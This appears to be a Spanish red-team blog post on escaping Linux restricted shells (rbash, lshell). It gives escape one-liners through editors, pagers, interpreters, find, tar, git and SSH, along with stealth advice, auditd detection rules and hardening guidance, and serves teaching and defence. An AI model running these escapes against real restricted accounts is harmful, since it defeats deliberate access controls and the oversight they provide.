---
title: "Evasión de Restricted Shells en Linux: De rbash y lshell a Ejecución Completa"
categories: [Ciberseguridad, Red Team]
tags: [Linux, Red Team, Shells, Evasion, Post-Explotacion, OpSec]
date: 2027-01-05
published: true
page_id: 42
---

{% assign _026_enum_ofensiva = site.posts | where: "page_id", 26 | first %}
{% assign _027_estabilizacion_shells = site.posts | where: "page_id", 27 | first %}
{% assign _031_evasion_deteccion_opsec = site.posts | where: "page_id", 31 | first %}
{% assign _037_living_off_the_land = site.posts | where: "page_id", 37 | first %}

Al conseguir acceso inicial a un servidor bastión, un entorno de soporte o un laboratorio endurecido, es frecuente caer en una **Restricted Shell** (`rbash`, `rksh`, `rzsh` o *wrappers* en Python como `lshell`). Intentas ejecutar `cd /tmp`, invocar `/bin/sh` o redirigir salida con `>` y el sistema devuelve un error inmediato.

Sin embargo, una *restricted shell* rara vez debe considerarse un límite de seguridad autónomo: **sus restricciones pertenecen al proceso de la shell**. Si un binario permitido puede invocar `execve()` o `system()`, el proceso hijo puede no heredar todas esas restricciones. En este manual de campo analizamos cómo funcionan estos entornos, las técnicas de escape organizadas por categoría, su huella en logs y por qué no deben usarse como única barrera defensiva.

> **Aviso de laboratorio:** Todas las pruebas y comandos de este artículo deben ejecutarse únicamente en entornos propios, laboratorios controlados o sistemas con autorización explícita por escrito.

### 📋 Ficha Técnica

| Atributo | Detalle |
| :--- | :--- |
| **Entorno** | GNU/Linux (`rbash`, `rksh`, `rzsh`, `lshell` y *wrappers* SSH con `ForceCommand`) |
| **Herramientas** | Builtins de shell, editores/paginadores (`vim`, `less`, `more`), intérpretes (`python3`, `awk`, `perl`), `ssh`, `find`, `tar` |
| **Enfoque** | Mecánica interna de restricción, enumeración sin ruido, escapes por categoría, OpSec, detección (`auditd`/`eBPF`) y diseño seguro |
| **Relación** | <a href="{{ _026_enum_ofensiva.url }}">Complementa Enumeración Ofensiva</a> (`#026`), <a href="{{ _027_estabilizacion_shells.url }}">Estabilización de Shells</a> (`#027`), <a href="{{ _031_evasion_deteccion_opsec.url }}">OpSec</a> (`#031`) y <a href="{{ _037_living_off_the_land.url }}">Living off the Land</a> (`#037`) |

## Índice

* [1. Qué bloquea realmente una Restricted Shell (y por qué es frágil)](#que-bloquea)
* [2. Enumeración rápida de bajo ruido al aterrizar](#enumeracion-inicial)
* [3. Técnicas de escape por categoría](#tecnicas-escape)
* [4. Escape en conexiones SSH antes de que cargue la shell](#escape-ssh)
* [5. Huella en logs, OpSec y detección con `auditd` / `eBPF`](#opsec-deteccion)
* [6. Por qué no bastan como única barrera defensiva](#hardening)
* [7. Matriz rápida de diagnóstico y escape](#matriz-escape)

<br>

---

<div id="que-bloquea"></div>

## 1. Qué bloquea realmente una Restricted Shell (y por qué es frágil)

No todas las shells restringidas funcionan igual. Entender su mecanismo interno evita probar comandos condenados a fallar y hacer ruido innecesario en los logs.

### Shells nativas restringidas (`rbash`, `rksh`, `rzsh`)

Cuando Bash se invoca como `rbash` (o con `bash -r`), impone restricciones antes de presentar el prompt; los archivos de inicio se leen con la misma instancia restringida y pueden contener comandos limitados por ese modo:

* Bloquea **`cd`** (no puedes cambiar de directorio).
* Bloquea el uso de **`/`** en nombres de comandos (no puedes ejecutar `/bin/sh`).
* Marca como de solo lectura **`PATH`**, **`SHELL`**, **`ENV`**, **`BASH_ENV`** y **`HISTFILE`**.
* Desactiva las redirecciones de salida (**`>`**, **`>>`**, **`>|`**, **`&>`**).
* Impide el uso de **`exec`** para reemplazar la shell y prohíbe usar `command -p` o `set +r`.

**¿Por qué puede fallar este modelo?** Las banderas de restricción son **estado interno del proceso `rbash`**, no un control del kernel (como `seccomp` o `AppArmor`). Un binario permitido que lance `/bin/sh` puede crear un proceso hijo sin el flag `-r`; el resultado depende de cómo se invoque la shell y de las políticas externas aplicadas.

### Wrappers en espacio de usuario (`lshell`, *scripts* propios)

Herramientas como **`lshell`** (escrita en Python) operan con listas blancas (`allowed`) y listas negras (`forbidden`) mediante expresiones regulares. Sus fallos clásicos suelen estar en:
* No validar correctamente **subshells** o **sustitución de comandos (`$()`, backticks)**.
* Permitir **comillas** o caracteres de escape que rompen la expresión regular.
* Incluir binarios genéricos (`vim`, `less`, `scp`, `rsync`, `find`, `awk`, `git`) dentro de la lista blanca.

<br>

---

<div id="enumeracion-inicial"></div>

## 2. Enumeración rápida de bajo ruido al aterrizar

Antes de lanzar pruebas a ciegas, ejecuta un reconocimiento mínimo con *builtins* y utilidades básicas para saber qué shell tienes, qué hay en tu `PATH` y qué binarios están accesibles (en línea con <a href="{{ _026_enum_ofensiva.url }}">Enumeración Ofensiva y Reconocimiento de Bajo Ruido en Linux</a>):

```bash
# Identificar el proceso, la shell y los flags activos ("r" confirma modo restringido)
❯ echo "$SHELL"
❯ echo "$-"

# Revisar el PATH efectivo y listar los binarios disponibles en cada directorio
❯ echo "$PATH"
❯ echo "$PATH" | tr ':' '\n' | while read d; do echo "=== $d ==="; echo "$d"/*; done

# Comprobar builtins y comandos disponibles sin usar rutas con "/"
❯ compgen -b
❯ type vim vi rvim less more man awk sed python3 perl ruby find tar git ssh scp 2>/dev/null

# Revisar variables de entorno heredadas (por si hay rutas o tokens útiles)
❯ env
```

> **Tip operativo:** Si `ls` no existe en `PATH` o está bloqueado en `lshell`, recuerda que el *globbing* de Bash (`echo *`, `echo /usr/bin/*`) lista archivos directamente desde la memoria del proceso sin ejecutar ningún binario externo ni dejar rastro de `execve`.

<br>

---

<div id="tecnicas-escape"></div>

## 3. Técnicas de escape por categoría

Una vez identificado qué binarios están en `PATH` o en la lista blanca, el escape sigue la misma filosofía de <a href="{{ _037_living_off_the_land.url }}">Living off the Land en Linux</a>.

### Categoría A: Editores y paginadores (`vim`, `vi`, `less`, `more`, `man`)

Son la vía más limpia y frecuente porque muchos administradores los dejan permitidos para leer logs o editar configuraciones:

```bash
# En vim / vi: lanzar una shell sin restricciones
:set shell=/bin/sh
:shell
# O directamente desde el modo comando:
:!sh

# En less / more / man: ejecutar comando cuando el paginador está activo
!/bin/sh
```

* **Si `vim` está restringido (`rvim` o `vim -Z`):** la ejecución con `:!` puede estar deshabilitada. Comprueba también si el binario incluye funciones de scripting que no estén bloqueadas por las restricciones de la distribución.
* **Si `less` se cierra solo:** ocurre cuando el archivo cabe en una sola pantalla. Pásale un archivo más largo (por ejemplo `/etc/passwd`) o usa `man` sobre cualquier comando existente.

### Categoría B: Intérpretes (`python3`, `perl`, `ruby`, `awk`, `sed`)

Si cualquiera de estos intérpretes está permitido en `PATH`, la restricción queda anulada de inmediato:

```bash
# Python 3 (generando PTY limpia para estabilización posterior)
❯ python3 -c 'import pty; pty.spawn("/bin/bash")'

# Perl
❯ perl -e 'exec "/bin/sh";'

# Ruby
❯ ruby -e 'exec "/bin/sh"'

# awk (muy común en servidores mínimos sin Python)
❯ awk 'BEGIN {system("/bin/sh")}'

# GNU sed
❯ sed -n '1e /bin/sh' /etc/passwd
```

### Categoría C: Utilidades de sistema (`find`, `tar`, `git`, `tee`, `expect`)

```bash
# find
❯ find . -maxdepth 1 -exec /bin/sh \; -quit

# tar
❯ tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh

# git (si permite subcomandos con paginador)
❯ git -p help
# Dentro del paginador escribir: !/bin/sh

# expect
❯ expect -c 'spawn /bin/sh; interact'
```

### Categoría D: Evasión en `lshell` y *wrappers* (comillas, *command substitution* y `echo`)

En *wrappers* que filtran por cadenas prohibidas (`;`, `|`, `&`, `sh`, `/`), los fallos más habituales permiten rodear la expresión regular:

```bash
# Command substitution en Bash/lshell
❯ echo $(id)
❯ echo `whoami`

# Romper firmas con comillas o barras invertidas
❯ /bin/s'h'
❯ \i\d

# Encadenar a través de un binario permitido que acepte exec
❯ yes | head -n 1 | xargs -I{} sh -c "id"
```

### Categoría E: El truco de `PATH` al salir y estabilización

Una vez fuera de `rbash`, recuerda que tu nueva shell puede haber heredado un `PATH` recortado. En un laboratorio autorizado puedes restablecerlo y aplicar los pasos de <a href="{{ _027_estabilizacion_shells.url }}">Estabilización de Shells y Control de Sesión en Linux</a>:

```bash
❯ export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
❯ export TERM=xterm-256color
```

<br>

---

<div id="escape-ssh"></div>

## 4. Escape en conexiones SSH antes de que cargue la shell

Si tienes credenciales SSH válidas contra una cuenta asignada a `rbash` (y `sshd_config` **no** impone un `ForceCommand` estricto), puedes solicitar a SSH que lance directamente otra shell u omita los archivos de perfil:

```bash
# Solicitar PTY y lanzar bash ignorando perfiles donde podría activarse la restricción
❯ ssh usuario@objetivo -t "bash --noprofile --norc"

# Ejecutar sh directamente si solo bash está enlazado a rbash
❯ ssh usuario@objetivo -t "/bin/sh"
```

* **Si `ForceCommand` está activo:** el comando anterior fallará. En ese caso, verifica si `sshd_config` deshabilitó **`scp` / `sftp`** y el **port forwarding** (`-L` / `-D`). A veces no puedes abrir una shell interactiva, pero sí descargar `~/.bashrc`, configuraciones internas o redirigir tráfico hacia servicios en `127.0.0.1`.

<br>

---

<div id="opsec-deteccion"></div>

## 5. Huella en logs, OpSec y detección con `auditd` / `eBPF`

Como analizamos en <a href="{{ _031_evasion_deteccion_opsec.url }}">Evasión de Detección y OpSec en Linux</a>, probar en ráfaga comandos prohibidos (`cd`, `export PATH=...`, `/bin/sh`) dispara registros inmediatos en `lshell` (`/var/log/lshell/` o `syslog`).

### Reglas `auditd` recomendadas para Blue Team

```bash
# Registrar ejecuciones de shells lanzadas desde editores, paginadores o intérpretes
-a always,exit -F arch=b64 -S execve -F exe=/bin/sh -F ppid!=1 -k shell_escape_attempt
-a always,exit -F arch=b64 -S execve -F exe=/bin/bash -F ppid!=1 -k shell_escape_attempt

# Vigilar cambios en la configuración de lshell o perfiles restringidos
-w /etc/lshell.conf -p wa -k lshell_config_change
```

Desde el lado defensivo con **`eBPF`**, puede ser útil correlacionar el **árbol de procesos (`parent_comm` → `comm`)** para investigar cuando binarios como `less`, `vim`, `awk` o `find` generan un hijo `/bin/sh` o `/bin/bash` en usuarios marcados como restringidos. La alerta debe validarse contra el rol normal de la cuenta para evitar falsos positivos.

Desde el lado ofensivo, en una auditoría real conviene **enumerar primero con `echo "$PATH"` y `type`**, elegir una única vía coherente con el rol del usuario y ejecutarla en un solo intento.

<br>

---

<div id="hardening"></div>

## 6. Por qué no bastan como única barrera defensiva

Una *restricted shell* debe considerarse, en el mejor de los casos, una **medida de contención contra errores accidentales**, nunca un límite de seguridad frente a un atacante autenticado. Para restringir realmente a un usuario:

1. **Evitar shells interactivas si no son necesarias:** usar `/usr/sbin/nologin` o `ForceCommand internal-sftp` con `ChrootDirectory` en `sshd_config` para transferencias.
2. **Aislamiento real a nivel de kernel:** si el usuario debe ejecutar comandos arbitrarios, encerrar la sesión en un **contenedor efímero** (rootless, `cgroup v2`, `seccomp` por defecto y `NoNewPrivs=yes`) o una micro-VM dedicada.
3. **Reducir al mínimo el `PATH` en `rbash`:** si aun así se mantiene una shell restringida, crear un directorio exclusivo propiedad de `root` con enlaces simbólicos **solo** a binarios estrictamente necesarios, sin editores, paginadores ni intérpretes.

<br>

---

<div id="matriz-escape"></div>

## 7. Matriz rápida de diagnóstico y escape

| Situación / Binario disponible | Vector de escape directo | Ruido típico en logs |
| :--- | :--- | :--- |
| **SSH sin `ForceCommand`** | `ssh user@host -t "bash --noprofile --norc"` | **Bajo** (sesión SSH normal con comando remoto). |
| **Editor / paginador (`vim`, `less`, `man`)** | `:!sh` o `!/bin/sh` | **Bajo–Medio** (relación padre-hijo `vim`/`less` → `sh`). |
| **Intérprete (`python3`, `perl`, `awk`, `ruby`)** | `pty.spawn("/bin/bash")` o `BEGIN {system("/bin/sh")}` | **Medio** (anómalo si el rol no usa el intérprete). |
| **Utilidades (`find`, `tar`, `git`, `expect`)** | `-exec /bin/sh \;` o `git -p help` → `!/bin/sh` | **Medio–Alto** en reglas de detección de comandos. |
| **Wrapper `lshell` con filtros débiles** | `$(cmd)`, comillas rotas o *globbing* | **Alto** si disparas múltiples comandos bloqueados en serie. |

# Cierre

Romper una *restricted shell* rara vez consiste en memorizar una lista infinita de trucos: basta con **leer el `PATH` real**, entender si el bloqueo vive en Bash o en un *wrapper*, y elegir el único binario permitido capaz de lanzar un proceso hijo sin el flag `-r`.
